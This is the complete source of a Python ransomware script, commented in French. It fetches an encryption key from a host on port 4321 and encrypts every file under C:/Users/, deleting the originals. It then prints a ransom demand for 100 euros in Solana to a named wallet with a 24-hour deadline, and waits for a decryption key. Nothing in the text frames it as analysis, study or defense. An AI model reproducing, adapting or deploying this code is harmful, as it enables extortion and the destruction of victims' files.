from cryptography.fernet import Fernet
import socket, os, pyfiglet

#définir la  fonction pour crypter les dossiers.
def encrypt(path):
    with open(path, "rb") as normal_file:
        with open(path + ".doomed", "wb") as encrypted_file:
            encrypted_content = fn.encrypt(normal_file.read())
            encrypted_file.write(encrypted_content)
            encrypted_file.close()
        normal_file.close()
    os.remove(path)

#définir la fonction pour  décrypter les  dossiers.
def decrypt(path):
    with open(path, "rb") as encrypted_file:
        with open(path[:-7], "wb") as normal_file:
            decrypted_content = fn.decrypt(encrypted_file.read())
            normal_file.write(decrypted_content)
            normal_file.close()
        encrypted_file.close()
    os.remove(path)

#créer un socket connect socket et envoyer les  clé.
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("192.168.1.139", 4321))
s.send(b'key')
key = s.recv(2048)
s.close

#créer Fernet object
fn = Fernet(key)

#Crypter  les  dossiers
for path, dirs, files in os.walk("C:/Users/"):
    for f in files:
        encrypt(os.path.join(path, f))

#Détruite  la clé et le fernet 
del key
del fn

#utilisé pyfiget pour print un ascii art
banner = pyfiglet.figlet_format("Dommage")
print(banner)

#loop infini pour attendre la  clé qui stop la boucle.
while True:
    print("24 heures avant déstruction des fichiers. Envoyer 100 euros en solana à ce portefeuille voler et nous vous rendons vos fichier : Aj9oeoZYHUxiP1XskBfRospmXBLrNnNyPnv8fUMnoKcK . 24 Heure pas une de plus.")  
    key = input ("Key ==")
    fn = Fernet(key)
    try:
        for path, dirs, files in os.walk('C:/users/'):
            for f in files:
                decrypt(os.path.join(path, f))
                print (os.path.join(path, f),"restored")
    except Exception as e:
        print ("Tu joue à quoi là ta juste à payer")
    else: 
        break
    